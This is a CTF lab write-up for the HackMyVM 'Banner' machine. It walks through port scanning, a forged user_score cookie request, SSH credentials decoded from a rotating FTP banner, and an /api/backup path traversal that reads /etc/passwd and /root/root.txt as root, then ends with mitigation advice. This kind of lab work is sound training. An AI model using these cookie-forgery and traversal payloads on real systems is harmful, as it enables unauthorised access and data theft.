---
layout: page
title: "Banner - HackMyVM Writeup"
subtitle: "Complete walkthrough detailing a Flask quiz with an unsigned user_score cookie, a rotating FTP banner whose phrase initials spell SSH credentials, and an unauthenticated /api/backup path traversal to root on Debian Linux"
permalink: /ctf/writeups/hackmyvm/banner/
platform: hackmyvm
machine_name: "Banner"
difficulty: Easy
os: Linux
---

## 🔍 Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ page.avatar_url | default: ('/assets/images/machines/' | append: page.machine_name | downcase | replace: ' ', '-' | replace: '_', '-' | append: '.png') | relative_url }}" alt="Banner" class="hmv-avatar-glow" onerror="this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Banner</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge easy">EASY</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Easy</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## 🗺 Attack Path Overview

```mermaid
graph TD
    A["Recon: FTP :21 rotating banner - SSH :22 - HTTP :8080 CTF Game Server quiz (Werkzeug/3.1.6, Python/3.9.2)"] --> B["Page source: score lives in unsigned cookie user_score, flag modal opens at 1000, #flagText default 111:banner"]
    B --> C["/api/questions leaks every answer, but 20 x 10 = 200 points max - below the 1000 threshold"]
    C --> D["POST /api/submit with Cookie: user_score=1000 -> X-Flag 111:banner - web flag"]
    D --> E["FTP 220- banner first line rotates 5 phrases (~60 s each, cycle 296.6 s): E:M AZE SEC WEL COM -> E:MAZESECWELCOM"]
    E --> F["Cyclic rotations split at ':' -> candidate 4 welcome:mazesec accepted by SSH -> uid=1000(welcome) -> user.txt"]
    F --> G["Decoys: sudo service sshd restart + rw-rw-rw- sshd_config, world-writable data/uploads, /api/serialize, PIN-locked Werkzeug debugger"]
    G --> H["/api/backup?file= joined onto /opt/ctf-game (main.py L566) as root -> ../../../../root/root.txt -> root flag"]
```

> [!NOTE]
> This writeup details the complete attack path for the **Banner** machine on the **HackMyVM** platform. Every stage was driven by an exclusive end-to-end Python solver (`hmv_banner_solver.py`) with screenshots rendered from its evidence crate — no off-the-shelf exploit path was required. The machine's name is the hint: the rotating FTP banner spells the SSH password, and the same web app that hands out the first flag also reads the last one through its backup helper.

---

## 🛰 Phase 1: Reconnaissance & Enumeration

### 1. Host Discovery & Port Scanning

```bash
nmap -sT -Pn -n -p- --max-rate 2500 -T4 --max-retries 1 -oN full_tcp.txt 192.168.100.44
nmap -sT -sV -sC -Pn -n -p21,22,8080 -oN services_detailed.txt 192.168.100.44
```

#### Open Ports:
- **Port 21/tcp**: FTP - vsftpd 2.0.8 or later
- **Port 22/tcp**: SSH - OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
- **Port 8080/tcp**: HTTP (nmap labels it `http-proxy`) - Werkzeug/3.1.6 Python/3.9.2

Three services, one of each. Nmap's title string for the web page is the UTF-8 Chinese text `网络安全知识挑战` ("Network Security Knowledge Challenge"), the fingerprint shows a 49,482-byte page and `OPTIONS` answers `Allow: OPTIONS, HEAD, GET`. The hostname `Banner` is only learned later from `/etc/hostname` and the SSH prompt.

### 2. The CTF Game Server on :8080

`GET /` returns a single self-contained quiz page. The HTML source is worth reading closely:

- a score widget renders the current score from `document.cookie` — key **`user_score`** — with no signature and no server-side session;
- a hidden flag modal compares that client-side score against **1000** and displays the cookie `flag` (fallback `'111:banner'`);
- `<div class="flag-text" id="flagText">111:banner</div>` is already in the markup.

The API surface is small and unauthenticated:

| Endpoint | Method | What it returns |
|----------|--------|-----------------|
| `/api/health` | GET | `restart_cleared`, `server` ("CTF Game Server"), `status` ("healthy"), `timestamp`, `version` ("1.0") |
| `/api/debug` | GET | `db_file` `/opt/ctf-game/data/users.db`, `scores_file` `/opt/ctf-game/data/scores.json`, `server_path` `/opt/ctf-game`, `questions_count` 20 |
| `/api/questions` | GET | 20 questions, `points: 10` each; every object carries its **`answer`** field |
| `/api/score?user=<name>` | GET | `{"score": 0, "user": "vulnquest58"}` |
| `/api/submit` | POST | accepts `{"id": ..., "answer": ...}`, adds points, returns score JSON |
| `/api/backup?file=<path>` | GET | raw content of a file relative to `/opt/ctf-game` (see Phase 3) |
| `/api/reset` | POST | wipes DB, scores, uploads |
| `/api/serialize` | POST | pickle helper - unused decoy |

The arithmetic settles the intended bypass: 20 questions x 10 points = **200 points maximum**, while the flag needs **1000**. No honest play can reach it — the score must be supplied.

### 3. The FTP Banner

A raw connect to port 21 returns a `220-` multi-line banner. The first line is the interesting one (ANSI colours stripped):

```
220-Elephants          :                       Mice
```

followed by an ASCII-art duck and the closing `220-Carefully observe the changes in the information above.` The banner is **not static**: the first line changes phrase on a roughly 60-second cycle. Sampling every 2.5 s reveals five distinct phrases before the first one repeats (119 samples, cycle 296.6 s):

| # | Phrase | Acronym |
|---|--------|---------|
| 1 | `Elephants : Mice` | `E:M` |
| 2 | `Amazing Zebras Eat` | `AZE` |
| 3 | `Snakes Eat Crickets` | `SEC` |
| 4 | `Wild Elephants Love` | `WEL` |
| 5 | `Clever Owls Make` | `COM` |

Joined in order the initials read `E:MAZESECWELCOM`. The phrase text is only the mnemonic — the *initials* spell the credential, and the colon in the first phrase is a separator, not a literal character of the stream. Splitting the cyclic stream at the colon leaves five candidates:

```
[1] E:MAZESECWELCOM -> e:mazesecwelcom
[2] AZESECWELCOME:M -> azesecwelcome:m
[3] SECWELCOME:MAZE -> secwelcome:maze
[4] WELCOME:MAZESEC -> welcome:mazesec   <- accepted by SSH
[5] COME:MAZESECWEL -> come:mazesecwel
```

---

## ⚡ Phase 2: Foothold - Cookie Tamper & Banner Credential

### 1. Tampering `user_score` - Web Flag `111:banner`

`/api/questions` gives away the answer key, so the only obstacle is the score itself. The server trusts the cookie and *adds* the earned points to it. Send the lowest-value submission with a forged starting score:

```
POST /api/submit HTTP/1.1
Host: 192.168.100.44:8080
Content-Type: application/json
Cookie: user_score=1000

{"id": 1, "answer": "A"}
```

Response:

```
HTTP/1.1 200 OK
Set-Cookie: user_score=1010; Expires=Thu, 17 Dec 2026 15:11:07 GMT; Max-Age=86400; Path=/
X-Current-Score: 1010
X-User-IP: 192.168.100.8
X-Request-Time: 1ms
Set-Cookie: flag=111:banner; Expires=Thu, 17 Dec 2026 15:11:07 GMT; Max-Age=86400; Path=/
X-Flag: 111:banner

{
  "score": 1010,
  "success": true,
  "total": 1000
}
```

The flag is returned in three places at once (`X-Flag`, `Set-Cookie: flag=`, and the page's modal). `111:banner` is the banner of uid 1001, the account `111` (`111:x:1001:1001::/home/ftpuser111:/usr/sbin/nologin`) seen later in `/etc/passwd`.

### 2. Banner Credential -> SSH as `welcome`

With `welcome:mazesec` in hand, SSH on 22 accepts the login:

```bash
ssh welcome@192.168.100.44
# welcome@192.168.100.44's password: mazesec
# id
# uid=1000(welcome) gid=1000(welcome) groups=1000(welcome)
# hostname
# Banner
# cat /home/welcome/user.txt
# flag{user-509fe78ad30da7792f576cd3a91a57fc}
```

The solver walks the rotation candidates in order, tries each against SSH and records which one is accepted (candidate 4/5, `WELCOME:MAZESEC`).

---

## 🔑 Phase 3: Privilege Escalation

### 1. Decoys Around `welcome`

`welcome` is a normal, unprivileged user — there is no local user-to-root step here. The host is enumerated to prove it:

```bash
id
# uid=1000(welcome) gid=1000(welcome) groups=1000(welcome)
sudo -n -l 2>&1
# User welcome may run the following commands on Banner:
#     (root) NOPASSWD: /sbin/service sshd restart
ls -la /etc/ssh/sshd_config
# -rw-rw-rw- 1 root root 3275 Mar 18  2026 /etc/ssh/sshd_config
ls -la /opt/ctf-game /opt/ctf-game/data /opt/ctf-game/uploads
```

- **Sudo is a decoy.** `(root) NOPASSWD: /sbin/service sshd restart` is the only grant. Restarting `sshd` runs a fixed init script with no user-controlled arguments; there is no editor, pager or wildcard to abuse.
- **`sshd_config` is world-writable** (`-rw-rw-rw-`, 3275 bytes, owned by root). It is tempting, but the only way to make sshd *reload* it as root is the `service sshd restart` grant — and a config edit alone does not execute code.
- `/opt/ctf-game` holds the Flask app: `main.py` (24,228 B), `deploy.sh` (4,044 B), `start.sh` (1,064 B), `logs/`, `static/`, `templates/`, `data/`, `uploads/`.
- `/opt/ctf-game/data` and `/opt/ctf-game/uploads` are `drwxrwxrwx root root`; `data` holds only a zero-byte `users.db` and `uploads/` is empty. `init_db()` -> `clear_all_data()` wipes both on every start.
- `/root` is not readable by `welcome` (permission denied).

What *is* interesting is the application itself: it runs as **root** (systemd unit `ctf-game.service`, `User=root`, `debug=True`, `threaded=True`, logging to `/opt/ctf-game/logs/server.log`), and its `/api/backup` route is reachable without any login.

### 2. The `file` Parameter Path Traversal

`/api/backup` is meant to serve a backup file from the app directory. Its implementation (`main.py`, line 566) is:

```python
open(f"{BASE_DIR}/{file}")
```

with `BASE_DIR = /opt/ctf-game`, returned as `content, 200, {'Content-Type': 'application/json'}` — no `secure_filename`, no `os.path.commonpath` check, no auth. The parameter is simply concatenated, so `../` reads any file the Flask process (root) can read:

```
GET /api/backup?file=../../../../etc/hostname
-> Banner                                     (7 bytes)

GET /api/backup?file=../../../../etc/passwd
-> ... welcome:x:1000:1000:,,,:/home/welcome:/bin/bash
   ftp:x:106:113:ftp daemon,,,:/srv/ftp:/usr/sbin/nologin
   111:x:1001:1001::/home/ftpuser111:/usr/sbin/nologin   (1501 bytes)

GET /api/backup?file=../../../../root/root.txt
-> flag{root-fc7fb423367bb7fccb411758f06f857a}            (44 bytes)
```

The `111` account explains the web flag: `111:banner` is that user's banner, and the app's default flag text is hard-coded. The root flag comes back as the HTTP body with `Content-Type: application/json` — the value is plain text, not JSON.

### 3. Decoys Evaluated and Discarded

- **`/api/serialize`** — a pickle-based helper; nothing calls it and it is not needed for either flag.
- **Werkzeug debugger** — live because `debug=True`, but PIN-locked. A `Host: localhost` request reaches the console; no PIN was derived or used.
- **`/api/debug`** — leaks absolute paths (`db_file`, `scores_file`, `server_path`) that confirm `BASE_DIR` for the traversal, but gives no credentials.
- **World-writable `data/` and `uploads/`** — wiped by `clear_all_data()` (deletes `users.db`, `scores.json`, `uploads/*` and `.restart_cleared`) on every start.

### 4. Cleanup

The solver's cleanup block (`loot/solver_run/cleanup.txt`) records the final state:

- the only server-side trace is **one score row** inserted into `/opt/ctf-game/data/users.db` by `POST /api/submit`; `init_db()` -> `clear_all_data()` removes it on every application start;
- no files were written to the target by the solver;
- `GET /api/health` still reports `status: healthy` after exploitation;
- the SSH workspace is clean: `/home/welcome` contains only `user.txt` and the default dotfiles (`.bash_history` and `.viminfo` are symlinks to `/dev/null`), and `find /home/welcome /tmp -maxdepth 1 -name 'vq_*'` returns `0`.

---

## 🤖 Automated Exploitation

Two exclusive scripts reproduce the engagement:

- **`hmv_banner_solver.py`** — IP-only chain: web triage (`GET /`, `/api/health`, `/api/debug`, `/api/questions`) → `user_score=1000` submit → web flag → raw FTP banner sampling every 2.5 s until the cycle closes → acronym stream + cyclic rotation candidates → paramiko SSH walk (candidate 4/5 `welcome:mazesec`) → host enumeration + `user.txt` → `/api/backup` traversal → root flag → cleanup in a `finally` block (exit `0` = success, `1` = recon failure, `2` = exploit failure). Artifacts land in `loot/solver_run/`.
- **`banner_shots.py`** — renders the seven evidence screenshots headlessly from those artifacts with selenium + ChromeDriver.

```bash
python tools/hmv_banner_solver.py 192.168.100.44
# exit code 0 - web flag + banner credential + user -> root flags recovered, target clean
```

---

## 🎯 Key Takeaways & Mitigation

1. **Never keep the score in a client-side cookie**: `user_score` was unsigned and trusted on write, so one forged value crossed the 1000-point threshold. Scores, quotas and entitlements belong in server-side state.
2. **Do not ship the answer key**: `/api/questions` included the `answer` field for every question. Strip solutions from anything the client can fetch, and do not hard-code flag strings as UI fallbacks.
3. **Service banners leak**: the rotating FTP welcome message spelled the SSH password through the initials of its five phrases. Banners should carry a static, generic greeting — never data, never patterns.
4. **Path traversal in file-serving APIs**: `/api/backup?file=` concatenated its parameter onto a base directory and opened it as root. Use `os.path.basename`/`commonpath` containment, serve only allowlisted backup names, and run the app unprivileged.
5. **Decoys do not replace the root cause**: the sudo `service sshd restart` grant, the `rw-rw-rw-` `sshd_config`, the world-writable `data/`/`uploads/` and the PIN-locked debugger all look promising and lead nowhere — the real root read was the unauthenticated backup helper.
6. **Label error responses honestly**: `/api/backup` declared `application/json` while returning raw file text; do not parse a successful response as JSON without checking the body.

---

*Writeup by: vulnquest58 | Date: 16 December 2026*
